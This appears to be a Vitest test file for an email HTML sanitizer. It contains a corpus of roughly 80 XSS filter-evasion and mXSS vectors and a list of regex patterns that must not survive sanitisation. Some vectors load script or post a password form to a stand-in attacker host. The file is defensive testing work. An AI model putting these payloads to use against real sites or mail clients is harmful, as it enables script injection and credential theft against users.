import { describe, expect, it } from "vitest";
import { SANITIZER_VERSION, normalizeLink, safeImageSrc, safeLinkHref, sanitizeEmailHtml } from "@/lib/communication-html/sanitizer";
import { scanHtml } from "@/lib/communication-html/html-scan";

// P3 WP-3C: the one shared HTML sanitizer. Every vector in the corpus must come out neutralised:
// no script, no event handler, no dangerous URL scheme, no form/iframe/object/embed, no CSS
// expression, no url() other than https, no position:fixed, no <style>/<link>/<meta>/<base>.
// The corpus mixes OWASP XSS filter-evasion classics, mXSS shapes and email-specific tricks.

const CORPUS: string[] = [
  `<script>alert(1)</script>`,
  `<SCRIPT SRC=https://evil.example/xss.js></SCRIPT>`,
  `<scr<script>ipt>alert(1)</scr</script>ipt>`,
  `<img src=x onerror=alert(1)>`,
  `<img src="https://ok.example/a.png" onerror="alert(1)" alt="a">`,
  `<IMG SRC="javascript:alert('XSS');">`,
  `<IMG SRC=JaVaScRiPt:alert('XSS')>`,
  `<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>`,
  `<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>`,
  `<IMG SRC="jav\tascript:alert('XSS');">`,
  `<IMG SRC="jav&#x09;ascript:alert('XSS');">`,
  `<IMG SRC="jav&#x0A;ascript:alert('XSS');">`,
  `<IMG SRC=" &#14;  javascript:alert('XSS');">`,
  `<a href="javascript:alert(1)">x</a>`,
  `<a href="JAVASCRIPT:alert(1)">x</a>`,
  `<a href="  javascript:alert(1)">x</a>`,
  `<a href="java&#x0D;script:alert(1)">x</a>`,
  `<a href="&#x6a;avascript:alert(1)">x</a>`,
  `<a href="vbscript:msgbox(1)">x</a>`,
  `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>`,
  `<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">`,
  `<img src="data:image/png;base64,iVBORw0KGgo=" alt="pixel">`,
  `<a href="file:///etc/passwd">x</a>`,
  `<a href="//evil.example/path">protocol relative</a>`,
  `<img src="http://insecure.example/a.png" alt="http image">`,
  `<a href="https://user:pass@evil.example/">creds</a>`,
  `<body onload=alert(1)>hi</body>`,
  `<div onmouseover="alert(1)">hover</div>`,
  `<p onclick=alert(1) style="color:red">click</p>`,
  `<svg onload=alert(1)><circle r="5"/></svg>`,
  `<svg><script>alert(1)</script></svg>`,
  `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>`,
  `<iframe src="https://evil.example"></iframe>`,
  `<iframe srcdoc="<script>alert(1)</script>"></iframe>`,
  `<object data="https://evil.example/x.swf"></object>`,
  `<embed src="https://evil.example/x.swf">`,
  `<applet code="x"></applet>`,
  `<form action="https://evil.example/steal"><input name="password" type="password"><button>Go</button></form>`,
  `<input type="image" src="x" onerror="alert(1)">`,
  `<textarea><script>alert(1)</script></textarea>`,
  `<select><option>a</option></select>`,
  `<meta http-equiv="refresh" content="0;url=javascript:alert(1)">`,
  `<base href="https://evil.example/">`,
  `<link rel="stylesheet" href="https://evil.example/x.css">`,
  `<style>@import url(https://evil.example/x.css); body{background:url(javascript:alert(1))}</style>`,
  `<div style="background-image: url(javascript:alert(1))">bg</div>`,
  `<div style="background-image: url(http://evil.example/track.gif)">bg</div>`,
  `<div style="background:url(https://evil.example/track.gif)">shorthand url</div>`,
  `<div style="width: expression(alert(1));">ie</div>`,
  `<div style="w\\idth: exp\\ression(alert(1))">escaped</div>`,
  `<div style="behavior: url(x.htc)">htc</div>`,
  `<div style="-moz-binding: url(https://evil.example/x.xml#xss)">moz</div>`,
  `<div style="position: fixed; top:0; left:0; width:100%; height:100%">overlay</div>`,
  `<div style="position:absolute;top:0">abs</div>`,
  `<div style="color: red; /* */ background: url(https://x)">comment</div>`,
  `<div style="color:var(--x)">var</div>`,
  `<span style="font-family: &quot;x&quot;;color:red">ok-ish</span>`,
  `<a href="https://ok.example" target="_top">target</a>`,
  `<a href="https://ok.example" onfocus="alert(1)" autofocus>focus</a>`,
  `<details open ontoggle=alert(1)>x</details>`,
  `<video><source onerror="alert(1)"></video>`,
  `<audio src=x onerror=alert(1)>`,
  `<marquee onstart=alert(1)>x</marquee>`,
  `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`,
  `<template><script>alert(1)</script></template>`,
  `<!--<img src=x onerror=alert(1)>-->`,
  `<![CDATA[<script>alert(1)</script>]]>`,
  `<div id="x" class="y" data-x="1">attrs</div>`,
  `<img srcset="https://ok.example/a.png 1x, javascript:alert(1) 2x" src="https://ok.example/a.png" alt="s">`,
  `<a href="https://ok.example/?q={{system.unsubscribe_url}}" style="color:expression(1)">x</a>`,
  `<table background="javascript:alert(1)"><tr><td background="javascript:alert(1)">t</td></tr></table>`,
  `<a href="mailto:a@example.com?subject=hi&body=<script>">mail</a>`,
  `<a href="tel:+911234567890" onclick="x()">call</a>`,
  `<xmp><script>alert(1)</script></xmp>`,
  `<isindex action="javascript:alert(1)" type="image">`,
  `<a href="https://ok.example/" style="position : FIXED">case</a>`,
  `<div style="background-image:url( 'https://ok.example/bg.png' )">https bg</div>`,
  `"><script>alert(1)</script>`,
  `<img """><script>alert(1)</script>">`,
];

const FORBIDDEN: Array<[string, RegExp]> = [
  ["script tag", /<\s*script/i],
  ["event handler", /\son[a-z]+\s*=/i],
  ["javascript: url", /javascript\s*:/i],
  ["vbscript: url", /vbscript\s*:/i],
  ["data: url", /data\s*:/i],
  ["file: url", /file\s*:/i],
  ["iframe", /<\s*iframe/i],
  ["object", /<\s*object/i],
  ["embed", /<\s*embed/i],
  ["applet", /<\s*applet/i],
  ["form", /<\s*form/i],
  ["input", /<\s*input/i],
  ["button", /<\s*button/i],
  ["textarea", /<\s*textarea/i],
  ["select", /<\s*select/i],
  ["meta", /<\s*meta/i],
  ["base", /<\s*base/i],
  ["link tag", /<\s*link/i],
  ["style tag", /<\s*style/i],
  ["svg", /<\s*svg/i],
  ["math", /<\s*math/i],
  ["template", /<\s*template/i],
  ["css expression", /expression\s*\(/i],
  ["behavior", /behavior\s*:/i],
  ["moz binding", /-moz-binding/i],
  ["fixed position", /position\s*:\s*fixed/i],
  ["absolute position", /position\s*:\s*absolute/i],
  ["non-https url()", /url\((?!\s*['"]?https:\/\/)/i],
  ["css escape", /style="[^"]*\\/i],
  ["protocol-relative href", /href="\/\//i],
  ["http image", /src="http:/i],
  ["credentials in url", /https:\/\/[^/"]*@/i],
  ["class attribute", /\sclass=/i],
  ["id attribute", /\sid=/i],
  ["data attribute", /\sdata-[a-z]/i],
  ["srcset", /srcset/i],
  ["target other than _blank", /target="(?!_blank")/i],
  ["background attribute", /\sbackground=/i],
  ["comment", /<!--/],
];

describe("sanitizer XSS corpus", () => {
  it("has at least 50 vectors", () => {
    expect(CORPUS.length).toBeGreaterThanOrEqual(50);
  });

  it.each(CORPUS.map((vector, index) => [index, vector]))("vector %i is neutralised", (_index, vector) => {
    const { html, sanitizerVersion } = sanitizeEmailHtml(vector as string);
    for (const [label, pattern] of FORBIDDEN) {
      expect(pattern.test(html), `${label} survived in: ${html}`).toBe(false);
    }
    // The output is normalized HTML the pipeline can always scan (tokens, links, preview).
    expect(() => scanHtml(html)).not.toThrow();
    // Idempotent: a second pass changes nothing.
    expect(sanitizeEmailHtml(html).html).toBe(html);
    expect(sanitizerVersion).toBe(SANITIZER_VERSION);
  });
});

describe("sanitizer keeps email-safe content", () => {
  it("keeps tables, inline styles, https images, links and tokens", () => {
    const input = `<table role="presentation" width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td align="center" bgcolor="#ffffff" style="padding:12px 24px;color:#202124;font-family:Arial, Helvetica, sans-serif;font-size:16px">`
      + `<h1 style="margin:0">Hi {{first_name}}</h1><img src="https://cdn.example/logo.png" alt="Logo" width="120">`
      + `<a href="https://example.com/offer?id={{lead_id}}&amp;x=1" style="color:#1a73e8">Offer</a> <a href="mailto:hi@example.com">Mail</a> <a href="tel:+911234567890">Call</a>`
      + `<a href="{{system.unsubscribe_url}}" ses:no-track>Unsubscribe</a><p>{{system.postal_address}}</p></td></tr></table>`;
    const { html, changed, removedTags } = sanitizeEmailHtml(input);
    expect(html).toContain('role="presentation"');
    expect(html).toContain('cellpadding="0"');
    expect(html).toContain("padding:12px 24px");
    expect(html).toContain('src="https://cdn.example/logo.png"');
    expect(html).toContain('alt="Logo"');
    expect(html).toContain('href="https://example.com/offer?id={{lead_id}}&amp;x=1"');
    expect(html).toContain('href="mailto:hi@example.com"');
    expect(html).toContain('href="tel:+911234567890"');
    expect(html).toContain('<a href="{{system.unsubscribe_url}}" ses:no-track>');
    expect(html).toContain("Hi {{first_name}}");
    expect(html).toContain("{{system.postal_address}}");
    expect(removedTags).toEqual([]);
    expect(changed).toBe(true); // only normalisation (style spacing)
  });

  it("allows https background images and http links (the link checks warn about http)", () => {
    expect(sanitizeEmailHtml(`<div style="background-image:url(https://ok.example/bg.png)">x</div>`).html).toContain("url(https://ok.example/bg.png)");
    expect(sanitizeEmailHtml(`<a href="http://example.com">x</a>`).html).toContain('href="http://example.com"');
  });

  it("drops images whose source isn't https, and links into variables in the host or path", () => {
    expect(sanitizeEmailHtml(`<p>a<img src="http://x.example/a.png" alt="a">b</p>`).html).toBe("<p>ab</p>");
    expect(sanitizeEmailHtml(`<a href="https://{{host}}/x">x</a>`).html).toBe("<a>x</a>");
    expect(sanitizeEmailHtml(`<a href="https://ok.example/{{path}}">x</a>`).html).toBe("<a>x</a>");
  });

  it("reports which elements were removed and returns empty output for nothing allowed", () => {
    const result = sanitizeEmailHtml(`<script>x</script><iframe></iframe><form></form>`);
    expect(result.html).toBe("");
    expect(result.removedTags).toEqual(["form", "iframe", "script"]);
  });

  it("is deterministic", () => {
    const input = CORPUS.join("\n");
    expect(sanitizeEmailHtml(input).html).toBe(sanitizeEmailHtml(input).html);
  });

  it("records a version the database accepts", () => {
    expect(SANITIZER_VERSION).toMatch(/^[A-Za-z0-9._@+-]{1,64}$/);
  });
});

describe("link normalisation", () => {
  it("removes control characters and lower-cases the scheme", () => {
    expect(normalizeLink(" HTTPS://Example.com/A ")).toBe("https://Example.com/A");
    expect(normalizeLink("ja\nva\tscript:alert(1)")).toBe("javascript:alert(1)");
    expect(safeLinkHref("ja\nvascript:alert(1)")).toBeNull();
    expect(safeLinkHref("MAILTO:a@example.com")).toBe("mailto:a@example.com");
    expect(safeLinkHref("{{system.preference_url}}")).toBe("{{system.preference_url}}");
    expect(safeLinkHref("/relative/path")).toBeNull();
  });

  it("images are https only", () => {
    expect(safeImageSrc("https://cdn.example/a.png")).toBe("https://cdn.example/a.png");
    expect(safeImageSrc("http://cdn.example/a.png")).toBeNull();
    expect(safeImageSrc("data:image/png;base64,AAAA")).toBeNull();
    expect(safeImageSrc("https://cdn.example/{{x}}.png")).toBeNull();
  });
});
